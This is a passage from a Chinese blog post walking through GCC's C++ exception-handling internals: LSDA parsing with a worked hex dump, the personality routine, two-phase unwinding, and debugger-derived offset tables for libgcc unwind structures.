    ......
     else if (aug[0] == 'P')
	{
	  _Unwind_Ptr personality;

	  p = read_encoded_value (context, *p, p + 1, &personality);
	  fs->personality = (_Unwind_Personality_Fn) personality;
	  aug += 1;
	}
           ......
      }
}
```

使用命令 `readelf --debug-dump=frames ./unwind` 可以输出程序的 `CIE` 和 `FDE`。以 `unwind` 程序为例，下图展示了部分 `CIE` `FDE`。其中地址区间 `0x401216-0x4012a5` 与 `0x4012f8-0x401371`两个 `FDE` 对应都是偏移为 `0x80` 的 `CIE` 。该 `CIE` 的 `Augmentation` 字段含有 `P`，再通过 `IDA` 观察上面提到的两个区间，发现都包含 `catch`。

![image-20250111222742873](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/image-20250111222742873.png)

发现 `CIE` 中记录了 `P` 后，将 `personality` 函数指针赋值。回到 `_Unwind_RaiseException` 函数，在执行 `uw_update_context` 之前判断了 `fs.personality` 是否存在，如果存在的话，就调用 `fs.personality` 函数指针。

```c
 while (1)
   {
     _Unwind_FrameState fs;
     code = uw_frame_state_for (&cur_context, &fs);

     if (code == _URC_END_OF_STACK)
return _URC_END_OF_STACK;

     if (code != _URC_NO_REASON)
return _URC_FATAL_PHASE1_ERROR;
     if (fs.personality)
{
  code = (*fs.personality) (1, _UA_SEARCH_PHASE, exc->exception_class,
			    exc, &cur_context);
  if (code == _URC_HANDLER_FOUND)
    break;
  else if (code != _URC_CONTINUE_UNWIND)
    return _URC_FATAL_PHASE1_ERROR;
}

     /* Update cur_context to describe the same frame as fs.  */
     uw_update_context (&cur_context, &fs);
   }
```

当要更新（但还未更新）的函数中存在 `cleanup` 和 `handler`（通过 `FDE` 找到 `CIE` ，判断 `CIE` 中的 `Augmentation` 字段来实现的）时，会在执行 `uw_update_context` 之前先进入 `personality` 函数。至此又到了文章开头讨论区间时分析的 `__gxx_personality_v0` 函数，简单来说，`__gxx_personality_v0` 通过解析 `LSDA` 中的数据执行不同的分支进行判断存在的是 `cleanup` 还是 `handler`。

#### 解析.gcc_except_table中数据

`.gcc_except_table` 中存放的是 `LSDA` 。`LSDA` 由四部分组成，分别是 `LSDA Header` `Call-Site Table` `Action Table` `Type Table`，结构如下（图片来源于网络）。

![image-20250116235734353](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/image-20250116235734353.png)

我没有从网上找到有很详细的资料对一组实际的 `LSDA` 原数据进行解析，尽管在这个 [PDF](http://www.hexblog.com/wp-content/uploads/2012/06/Recon-2012-Skochinsky-Compiler-Internals.pdf) 中44页开始有介绍 `LSDA` 中各字段，但不实际分析一个 `LSDA` 数据依然云里雾里。因此我分析了 `parse_lsda_header` 和 `__gxx_personality_v0` 里面的代码。下面来结合源码，让我们搞清楚这些原数据是怎么帮助 `personality` 函数工作的。

以上文编译的 `unwind` 程序为例，`LSDA` 原数据如下。

```
readelf -x .gcc_except_table ./unwind
Hex dump of section '.gcc_except_table':
  0x00402230 ff9b1901 111c0523 01300500 00571472 .......#.0...W.r
  0x00402240 00840105 00000100 c81d0000 ff9b1901 ................
  0x00402250 100d1428 01350500 0050055c 006e0500 ...(.5...P.\.n..
  0x00402260 00010000 ac1d0000                   ........
```

从 `__gxx_personality_v0` 函数开始看，其中有一行代码  `p = parse_lsda_header (context, language_specific_data, &info);`，在 `parse_lsda_header` 函数中对一些字段进行了解析，`language_specific_data` 就是 `LSDA` 的起始地址（0x402230）。

下面是 `parse_lsda_header` 源代码，第八行  `lpstart_encoding = *p++;` 从 `LSDA` 中取了一个字节赋值给变量 `lpstart_encoding`，它的含义是 `Landing Pad` 起始地址的编码方式。如果该值不是 `0xff` 那么会再读取数据，作为 `info->LPStart`（`Landing Pad` 起始地址）。但从例子的原始数据来看，读取的是 `0xff`，所以 `info->LPStart` 是调用 `_Unwind_GetRegionStar` 函数获得的。接着读取一个字节作为 `info->ttype_encoding`，它是 `Type table` 的编码方式。如果该值不是 `0xff` 那么 `info->TType` 再从原始数据读取一个 `uleb128` 值（0x19） 再加上当前指针（0x402233），也就是 `0x40224C` ，`info->TType` 代表 `Type table` 的起始地址。再读取一个字节（0x01）作为 `info->call_site_encoding`，它表示 `call_site Table` 的编码方式，最后再读取一个 `uleb128` 数据（0x11）加上当前指针（0x402235），也就是 `0x402246`，`info->action_table` 代表 `action_table` 的起始地址。

```c
static const unsigned char *
parse_lsda_header (_Unwind_Context *context, const unsigned char *p,
		   lsda_header_info *info)
{
  _uleb128_t tmp;
  unsigned char lpstart_encoding;
  info->Start = (context ? _Unwind_GetRegionStart (context) : 0);
  lpstart_encoding = *p++;
  if (lpstart_encoding != DW_EH_PE_omit)
    p = read_encoded_value (context, lpstart_encoding, p, &info->LPStart);
  else
    info->LPStart = info->Start;
  info->ttype_encoding = *p++;
  if (info->ttype_encoding != DW_EH_PE_omit)
    {
      p = read_uleb128 (p, &tmp);
      info->TType = p + tmp;
    }
  else
    info->TType = 0;
  info->call_site_encoding = *p++;
  p = read_uleb128 (p, &tmp);
  info->action_table = p + tmp;
  return p;
}
```

总结一下上面的代码，依次解析了 `LSDA Header` 中的 Landing Pad起始地址编码方式、Landing Pad起始地址、Type Table编码方式、Type Table起始偏移、Call-Site Table编码方式、Call-Site Table长度。**注意：起始偏移指的是 `LSDA` 中原始数据该字段解析的值，而起始地址表示源码中已经将基地址指针 `p` 和偏移相加后的值。**

根据上面分析得出， `LSDA` 原始数据中 `LSDA Header` 是 `FF 9B 19 01 11`。

| 字节 | 字段名称 | 值 | 含义 |
| --- | --- | --- | --- |
| `0xFF` | Landing Pad起始地址编码方式 | `DW_EH_PE_omit` | Landing Pad 起始地址省略，需通过 `_Unwind_GetRegionStart()` 获取 |
| `0x9B` | Type Table 编码方式 | `DW_EH_PE_sdata4` | Type Table 的偏移量为 4 字节的有符号整数 |
| `0x19` | Type Table起始偏移 | `0x19` | Type Table起始偏移加上p指针为Type Table在LSDA中地址 |
| `0x01` | Call-Site Table编码方式 | `DW_EH_PE_uleb128` | Call-Site Table 使用 ULEB128 编码。 |
| `0x11` | Call-Site Table长度 | `0x11` | Call-Site Table长度加上p指针，就可以定位到action table |

在 `LSDA Header` 之后的是 `Call-Site Table`，`Call-Site Table` 由多个 `Call-Site Entry` 组成，每个 `Call-Site Entry` 又由 `cs_start` `cs_len` `cs_lp` `cs_action` 四个字段组成。

```c
p = read_encoded_value (0, info.call_site_encoding, p, &cs_start);
p = read_encoded_value (0, info.call_site_encoding, p, &cs_len);
p = read_encoded_value (0, info.call_site_encoding, p, &cs_lp);
p = read_uleb128 (p, &cs_action);
```

在 `call_site_encoding` 中表示 `Call-Site Table` 里面的数据使用 `ULEB128` 编码，已知 `Call-Site Table` 的总长度为 `0x11` 字节，数据为 `1c 05 23 01 30 05 00 00 57 14 72 00 84 01 05 00 00`。下面分组中的 `Entry 4` 的 `cs_start` 为 `84 01` 的原因是 `0x84` 的控制位是 `1`，表示 `ULEB128` 编码还没有结束，需要继续读取下一个字节，尽管 `84 01` 表示的还是 `0x84`😅。

| Call-Site Entry | cs_start | cs_len | cs_lp | cs_action |
| --- | --- | --- | --- | --- |
| Entry 1 | 1c | 05 | 23 | 01 |
| Entry 2 | 30 | 05 | 00 | 00 |
| Entry 3 | 57 | 14 | 72 | 00 |
| Entry 4 | 84 01 | 05 | 00 | 00 |

但需要注意的是 `ip` 指针如果落在了一组 `Entry` 中，那么就不会再解析后面几组 `Entry`了。指针如果不依次移动，如何找到 `LSDA` 中的 `action table` 呢？因为知道 `Call-Site Table` 的长度，而 `action table` 就在 `Call-Site Table` 之后。 具体代码为 `action_record = info.action_table + cs_action - 1` 记录了 `action_table` 的位置，从上面原始数据来看，第一组解析的 `cs_action` 为 `1`，因此 `LSDA Header` 中的 `action_table(0x402246)` 就作为 `action_table` 的起始地址。

下面用 `p = action_record` 直接跳过了剩余的 `Call-Stie Entry`，依次解析了两个 `sleb128` 编码数据作为 `action table` 中的字段 `ar_filter` `ar_disp`。当 `ar_filter` 为 `0` 代表当前函数存在的是 `cleanup`。

```c
p = action_record;
p = read_sleb128 (p, &ar_filter);
read_sleb128 (p, &ar_disp);
```

| ar_filter | ar_disp |
| --- | --- |
| 01 | c8 |

在本例中 `ar_filter` 为 `1`，那么会执行 `catch_type = get_ttype_entry (&info, ar_filter)` 函数。`size_of_encoded_value (info->ttype_encoding)` 的返回值为 `4`，因此这里最后的 `i` 为 `4`。但作为 `read_encoded_value_with_base` 函数的第三个参数，它将 `info->TType(0x40224C)` 减去了 `4` 字节。这里非常有意思，参考下图（来自 [PDF](http://www.hexblog.com/wp-content/uploads/2012/06/Recon-2012-Skochinsky-Compiler-Internals.pdf) 46页）发现 `TTBase` 指向的并不是 `type table` 的起始地址，必须要再减去一个 `i`。

```c
static const std::type_info *
get_ttype_entry (lsda_header_info *info, _uleb128_t i)
{
  _Unwind_Ptr ptr;
  i *= size_of_encoded_value (info->ttype_encoding);
  read_encoded_value_with_base (
				info->ttype_encoding,
				info->ttype_base,
				info->TType - i, &ptr);
  return reinterpret_cast<const std::type_info *>(ptr);
}
```

![image-20250117005351063](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/image-20250117005351063.png)

再看一下简易版的 `read_encoded_value_with_base` 函数，通过判断 `info->ttype_encoding(0x9b)` 的值，进入分支执行  `result = u->s4`，`u->s4` 表示从 `u` 指向的内存地址读取四字节数据，也就是上文提到的 `info->TType - i => 0x40224C - 4 => type table真正的起始地址 0x402248` 。从 `LSDA` 的原始数据来看 `0x402248` 指向的是 `c81d0000` ，以小端序来读取，因此实际值为 `0x1dc8`。最后还有代码 `result += ((encoding & 0x70) == DW_EH_PE_pcrel ? (_Unwind_Internal_Ptr) u : base);` 也就是 `val` 为 `0x1dc8+0x402248 = 0x404010`。

```c
static const unsigned char *
read_encoded_value_with_base (unsigned char encoding, _Unwind_Ptr base,
			      const unsigned char *p, _Unwind_Ptr *val)
{
  union unaligned
    {
      void *ptr;
      unsigned u2 __attribute__ ((mode (HI)));
      unsigned u4 __attribute__ ((mode (SI)));
      unsigned u8 __attribute__ ((mode (DI)));
      signed s2 __attribute__ ((mode (HI)));
      signed s4 __attribute__ ((mode (SI)));
      signed s8 __attribute__ ((mode (DI)));
    } __attribute__((__packed__));

  const union unaligned *u = (const union unaligned *) p;
  _Unwind_Internal_Ptr result;

  if (encoding == DW_EH_PE_aligned)
......
  else
    {
      switch (encoding & 0x0f)
	{
......
	case DW_EH_PE_sdata4:
	  result = u->s4;
	  p += 4;
	  break;
......
	}
      if (result != 0)
	{
	  result += ((encoding & 0x70) == DW_EH_PE_pcrel
		     ? (_Unwind_Internal_Ptr) u : base);
	  if (encoding & DW_EH_PE_indirect)
	    result = *(_Unwind_Internal_Ptr *) result;
	}
    }

  *val = result;
  return p;
}
```

用 `IDA` 查看地址 `0x404010`，发现是指向实际的 `typeinfo` 对象地址（`_ZTIPKc`），这是一个 `std::type_info` 实例，用于描述 `const char*` 类型。

![image-20250117010809051](https://blog-1311372141.cos.ap-nanjing.myqcloud.com/images/image-20250117010809051.png)

有代码 `get_adjusted_ptr(catch_type, throw_type,&thrown_ptr)` ，再来看 `get_adjusted_ptr` 的源码。`throw_type` 指向抛出异常类型的 `std::type_info` 对象，而`catch_type` 指向 `catch` 块捕获类型的 `std::type_info` 对象。`__do_catch` 是一个成员函数，用于比较 `throw_type`（实际抛出的异常类型）和 `catch_type` 是否兼容。因为在 `unwind` 这个例子中 `throw` 和 `catch`的类型都是 `const char *`，所以这里 `get_adjusted_ptr` 会返回 `true`。该函数作用是判断抛出的异常类型是否能在 `type_table` 记录的异常类型信息中匹配。

```c
static bool
get_adjusted_ptr (const std::type_info *catch_type,
		  const std::type_info *throw_type,
		  void **thrown_ptr_p)
{
  void *thrown_ptr = *thrown_ptr_p;
  if (throw_type->__is_pointer_p ())
    thrown_ptr = *(void **) thrown_ptr;

  if (catch_type->__do_catch (throw_type, &thrown_ptr, 1))
    {
      *thrown_ptr_p = thrown_ptr;
      return true;
    }

  return false;
}
```

因此下面分支就会进入，将 `saw_handler` 赋值为 `true`，并将 `found_type` 赋值为 `found_handler`，表示在当前函数中找到了 `handler`。因为是搜索阶段，所以会进入分支 `if (actions & _UA_SEARCH_PHASE)` ， `foreign_exception` 为 `0`（在 `libstdc++-v3\libsupc++\unwind-cxx.h` 文件，定义了  `__GXX_INIT_PRIMARY_EXCEPTION_CLASS(c) c` 宏） ，因此 `save_caught_exception` 会保存状态信息，避免 `Phase 2` 中再次解析 `LSDA` ,最后返回 `_URC_HANDLER_FOUND`。

```c
  if (! catch_type
  || (throw_type
      && get_adjusted_ptr (catch_type, throw_type,
               &thrown_ptr)))
{
  saw_handler = true;
  break;
}
......
if (saw_handler)
	{
	  handler_switch_value = ar_filter;
	  found_type = found_handler;
	}
      else
	found_type = (saw_cleanup ? found_cleanup : found_nothing);
    }

 do_something:
   if (found_type == found_nothing)
     CONTINUE_UNWINDING;

  if (actions & _UA_SEARCH_PHASE)
    {
      if (found_type == found_cleanup)
	CONTINUE_UNWINDING;

      // For domestic exceptions, we cache data from phase 1 for phase 2.
      if (!foreign_exception)
        {
	  save_caught_exception(ue_header, context, thrown_ptr,
				handler_switch_value, language_specific_data,
				landing_pad, action_record);
	}
      return _URC_HANDLER_FOUND;
    }
```

### Phase 2

上文提到 `personality` 函数会返回 `_URC_HANDLER_FOUND`, 因此触发 `break` 跳出 `uw_frame_state_for` 和 `uw_update_context` 的循环，执行下面的代码。将找到 `handler` 时的 `context->CFA` 记录到 `exc->praivate_2` 中, `phase2` 栈回溯时再次遍历到此栈帧时则可以直接执行的 `handler` 并结束处理。通过 `_Unwind_RaiseException_Phase2` 和 `uw_install_context` （_Unwind_Resume和__cxa_begin_catch函数均未分析）完成栈回退并执行存在的 `cleanup`，最终执行 `catch` 中的代码。

```c
exc->private_1 = 0;
 exc->private_2 = uw_identify_context (&cur_context);

 cur_context = this_context;
 code = _Unwind_RaiseException_Phase2 (exc, &cur_context, &frames);
 if (code != _URC_INSTALL_CONTEXT)
   return code;

 uw_install_context (&this_context, &cur_context, frames);
```

分析 `_Unwind_RaiseException_Phase2` 函数，整体逻辑仍然是一个 `while` 循环，里面用 `uw_frame_state_for` 和 `uw_update_context` 来栈回退。上文提到，在 `Phase 1` 结束后记录了存在 `handler` 函数的 `CFA`，通过代码 `match_handler = (uw_identify_context (context) == exc->private_2 ? _UA_HANDLER_FRAME : 0);` 判断 `Phase 2` 是否回溯到了有 `handler` 的那个函数。 `match_handler` 被赋值不同，会导致在调用 `personality` 函数时走的分支不同。

```c
static _Unwind_Reason_Code
_Unwind_RaiseException_Phase2(struct _Unwind_Exception *exc,
			      struct _Unwind_Context *context,
			      unsigned long *frames_p)
{
  _Unwind_Reason_Code code;
  unsigned long frames = 1;

  while (1)
    {
      _Unwind_FrameState fs;
      int match_handler;

      code = uw_frame_state_for (context, &fs);

      /* Identify when we've reached the designated handler context.  */
      match_handler = (uw_identify_context (context) == exc->private_2
		       ? _UA_HANDLER_FRAME : 0);

      if (code != _URC_NO_REASON)
	/* Some error encountered.  Usually the unwinder doesn't
	   diagnose these and merely crashes.  */
	return _URC_FATAL_PHASE2_ERROR;

      /* Unwind successful.  Run the personality routine, if any.  */
      if (fs.personality)
	{
	  code = (*fs.personality) (1, _UA_CLEANUP_PHASE | match_handler,
				    exc->exception_class, exc, context);
	  if (code == _URC_INSTALL_CONTEXT)
	    break;
	  if (code != _URC_CONTINUE_UNWIND)
	    return _URC_FATAL_PHASE2_ERROR;
	}

      /* Don't let us unwind past the handler context.  */
      gcc_assert (!match_handler);

      uw_update_context (context, &fs);
      _Unwind_Frames_Increment (context, frames);
    }

  *frames_p = frames;
  return code;
}
```

当 `match_handler` 是 `_UA_HANDLER_FRAME` 则会在 `personality` 函数跳转至 `install_context`。首先进入 `else` 分支，因为 `handler_switch_value` 在跳转至 `install_context` 之前执行了 `restore_caught_exception` 恢复了 `Phase 1` 找到 `handler` 时的一些数据，依然是 `unwind` 的例子，这里 `handler_switch_value` 值为 `1`。

```c
 install_context:

  if ((actions & _UA_FORCE_UNWIND)
      || foreign_exception)
    {......}
  else
    {
      if (found_type == found_terminate)
	__cxa_call_terminate(ue_header);
      if (handler_switch_value < 0)
	{
	  parse_lsda_header (context, language_specific_data, &info);
	  info.ttype_base = base_of_encoded_value (info.ttype_encoding,
						   context);
......
	}
    }
  _Unwind_SetGR (context, __builtin_eh_return_data_regno (0),
		 __builtin_extend_pointer (ue_header));
  _Unwind_SetGR (context, __builtin_eh_return_data_regno (1),
		 handler_switch_value);
  _Unwind_SetIP (context, landing_pad);
  return _URC_INSTALL_CONTEXT;
}
```

`_Unwind_SetGR` 函数通过下面代码，更新了 `context->reg[0]` 和 `context->reg[1]` 寄存器的值。`_Unwind_SetIP` 则将 `landing_pad` (landing_pad的生成方式是info.LPStart + cs_lp，指向catch的代码)更新成 `context->ra`。

```c
ptr = (void *) (_Unwind_Internal_Ptr) context->reg[index];
* (_Unwind_Ptr *) ptr = val;
```

`personality` 函数执行结束后，通过 `break` 跳出了栈回退的代码。至此 `_Unwind_RaiseException_Phase2` 函数也返回 `_URC_INSTALL_CONTEXT`。

`uw_install_context` 作为宏定义在 `unwind-dw2.c` 文件，最终改变执行流的是  `__builtin_eh_return (offset, handler)`，通过 `handler+offset` 改变 `PC` 从而使执行流转到异常处理代码。

```c
#define uw_install_context(CURRENT, TARGET, FRAMES)			\
  do									\
    {									\
      long offset = uw_install_context_1 ((CURRENT), (TARGET));		\
      void *handler = __builtin_frob_return_addr ((TARGET)->ra);	\
      _Unwind_DebugHook ((TARGET)->cfa, handler);			\
      _Unwind_Frames_Extra (FRAMES);					\
      __builtin_eh_return (offset, handler);				\
    }									\
  while (0)
```

### 零零散散的补充

#### LSDA CIE FDE傻傻分不清

最开始看网上文章时，这三个分不清。

**位置：**

`LSDA` 位于 `.gcc_except_table`，而 `CIE` 和 `FDE` 都位于 `.eh_frame`。

**作用：**

`LSDA` 的数据辅助异常处理的捕获和类型匹配，而 `CIE` 和 `FDE` 主要用来辅助栈展开并辅助恢复 `current_context` 的上下文数据。

#### current和fs结构体分析及偏移量表格

`current` 的结构体类型定义在 `libgcc/unwind-dw2.c`

```c
struct _Unwind_Context
{
  _Unwind_Context_Reg_Val reg[__LIBGCC_DWARF_FRAME_REGISTERS__+1];
  void *cfa;
  void *ra;
  void *lsda;
  struct dwarf_eh_bases bases;
  /* Signal frame context.  */
#define SIGNAL_FRAME_BIT ((~(_Unwind_Word) 0 >> 1) + 1)
  /* Context which has version/args_size/by_value fields.  */
#define EXTENDED_CONTEXT_BIT ((~(_Unwind_Word) 0 >> 2) + 1)
  /* Bit reserved on AArch64, return address has been signed with A or B
     key.  */
#define RA_SIGNED_BIT ((~(_Unwind_Word) 0 >> 3) + 1)
  _Unwind_Word flags;
  /* 0 for now, can be increased when further fields are added to
     struct _Unwind_Context.  */
  _Unwind_Word version;
  _Unwind_Word args_size;
  char by_value[__LIBGCC_DWARF_FRAME_REGISTERS__+1];
};
```

这些字段都是调试程序时分析出来的，不保证一定正确，并且一些字段在分析时没有注意，暂无记录。调试的程序是 `x64` 架构。

| 字段 | 含义 | 偏移 |
| --- | --- | --- |
| reg.rax\reg.rbx\reg.rcx\reg.rdx \reg.rsi\reg.rdi\reg.rbp\reg.rsp \reg.r8\reg.r9\reg.r10\reg.r11 reg.r12\reg.r13\reg.r14\reg.r15\reg.rip | reg数组里面的成员依次是这17个寄存器 | reg.rax偏移是0 reg.rbx偏移是0x8 reg.rcx偏移是0x10 以此类推，最后的reg.rip偏移是0x80 |
| reg.? | reg数组有18个单元，最后一个作用未知 | reg.?偏移是0x88 |
| cfa | Canonical Frame Address，标准帧地址 | 0x90 |
| ra | 当前帧的返回地址 | 0x98 |
| lsda | Language-Specific Data Area，语言特定数据区 | 0xa0 |
| bases |  | 0xa8 |
| … | … | … |

`fs` 的结构体类型定义在 `libgcc/unwind-dw2.h`

```c
typedef struct
{
  /* Each register save state can be described in terms of a CFA slot,
     another register, or a location expression.  */
  struct frame_state_reg_info
  {
    struct {
      union {
	_Unwind_Word reg;
	_Unwind_Sword offset;
	const unsigned char *exp;
      } loc;
      enum {
	REG_UNSAVED,
	REG_SAVED_OFFSET,
	REG_SAVED_REG,
	REG_SAVED_EXP,
	REG_SAVED_VAL_OFFSET,
	REG_SAVED_VAL_EXP,
	REG_UNDEFINED
      } how;
    } reg[__LIBGCC_DWARF_FRAME_REGISTERS__+1];

    /* Used to implement DW_CFA_remember_state.  */
    struct frame_state_reg_info *prev;

    /* The CFA can be described in terms of a reg+offset or a
       location expression.  */
    _Unwind_Sword cfa_offset;
    _Unwind_Word cfa_reg;
    const unsigned char *cfa_exp;
    enum {
      CFA_UNSET,
      CFA_REG_OFFSET,
      CFA_EXP
    } cfa_how;
  } regs;

  /* The PC described by the current frame state.  */
  void *pc;

  /* The information we care about from the CIE/FDE.  */
  _Unwind_Personality_Fn personality;
  _Unwind_Sword data_align;
  _Unwind_Word code_align;
  _Unwind_Word retaddr_column;
  unsigned char fde_encoding;
  unsigned char lsda_encoding;
  unsigned char saw_z;
  unsigned char signal_frame;
  void *eh_ptr;
} _Unwind_FrameState;
```

| 字段 | 含义 | 偏移 |
| --- | --- | --- |
| regs.reg[rax].loc | reg的第1个寄存器是rax，loc表示恢复寄存器值的必要数据 | 0 |
| regs.reg[rax].how | reg的第1个寄存器是rax，how表示寄存器保存方式 | 0x8 |
| regs.reg[rbx].loc | reg的第2个寄存器是rbx，loc表示恢复寄存器值的必要数据 | 0x10 |
| regs.reg[rbx].how | reg的第2个寄存器是rbx，how表示寄存器保存方式 | 0x18 |
| … | 寄存器顺序和_Unwind_Context结构体中的reg成员一样，偏移也以此类推 | … |
| … | … | … |
| regs.reg[rip].loc | reg的第17个寄存器是rax，loc表示恢复寄存器值的必要数据 | 0x100 |
| regs.reg[rip].how | reg的第17个寄存器是rax，how表示寄存器保存方式 | 0x108 |
| regs.reg[?].loc | 这里reg数组中的单元也比寄存器数量多1，因此不确定多出来的这个内存单元作用 | 0x110 |
| regs.reg[?].how | … | 0x118 |
| regs.prev | 指向前一个 frame_state_reg_info 结构体的指针 | 0x120 |
| regs.cfa_offset | CFA根据cfa_reg指定的寄存器加上cfa+offset得到（cfa_how为CFA_REG_OFFSET时使用） | 0x128 |
| regs.cfa_reg | CFA根据cfa_reg指定的寄存器加上cfa+offset得到（cfa_how为CFA_REG_OFFSET时使用） | 0x130 |
| regs.cfa_exp | CFA地址表达式，描述了如何计算出栈帧的基准地址（cfa_how为CFA_EXP时使用） | 0x138 |
| regs.cfa_how | CFA的生成方式 | 0x140 |
| pc | 记录下一条即将执行的指令地址 | 0x148 |
| personality | 指向异常处理的个性化函数 | 0x150 |
| data_align | 数据对齐 | 0x158 |
| code_align | 代码对齐 | 0x160 |
| retaddr_column | 表示返回地址的列号，需要根据该字段恢复返回地址 | 0x168 |
| fde_encoding | FDE的编码方式 | 0x170 |
| lsda_encoding | LSDA的编码方式 | 0x171 |
| saw_z | 未知 | 0x172 |
| signal_frame | 信号帧标志位 | 0x173 |
| eh_ptr | 指向异常处理指针 | 0x178 |

## 尾声

这篇文章的编写零零散散持续了小一个月，用的很零碎的时间就导致了关联性比较差，各位如果仔细阅读也能发现文章的逻辑有点怪怪的。C++异常处理是一个有趣的过程，它在运行时可以跨越堆栈，最终直接跳转至异常处理的代码。这个原理引起了我的兴趣，因此我花费了不少时间来探究。但是否真的有实际场景能用上这篇文章作为参考，我无法确定。因此这篇文章读起来可能没有什么帮助，编写的初衷也仅仅是我探究完原理的记录而已。至于文章的段落逻辑比较怪，是因为编写跨度拉的太长，编写这篇文章的兴趣已经消退了不少，后面就不打算再写了。

实际上 `uw_install_context_1` `_Unwind_Resume` 函数分析、 `FDE` `CIE` 解析以及整个 `throw` 的调用流程图我原本都是打算写的，不过最后还是决定鸽了😥。后面打算看看 `CHOP(Catch Handler Oriented Programming)`，也就是关于C++异常处理来利用溢出漏洞，但不一定会再更新到这篇博客上了🤤。

## 参考文章

[gcc的异常处理机制 - tsecer - 博客园](https://www.cnblogs.com/tsecer/p/10487516.html)

[CPP 异常处理机制初探 - 先知社区](https://xz.aliyun.com/t/11525?time__1311=Cq0xRDcGD=q4lxGgx+ODIx7uYXikwLh3x#toc-0)

[C++异常处理源码与安全性分析_异常personal routine-CSDN博客](https://blog.csdn.net/lidan113lidan/article/details/121865210)

[c++ 异常处理（下）-睿初科技软件开发技术博客](https://brionas.github.io/2014/05/13/C++-Exception-Handle-2/)

[分享一次 C++ PWN 出题经历——深入研究异常处理机制-Pwn-看雪-安全社区](https://bbs.kanxue.com/thread-284745.htm#msg_header_h1_0)

[溢出漏洞在异常处理中的攻击利用手法-上 - 先知社区](https://xz.aliyun.com/t/12967?time__1311=GqGxuD9Qdiq052x+xCwhhmDOQP3qAIox)
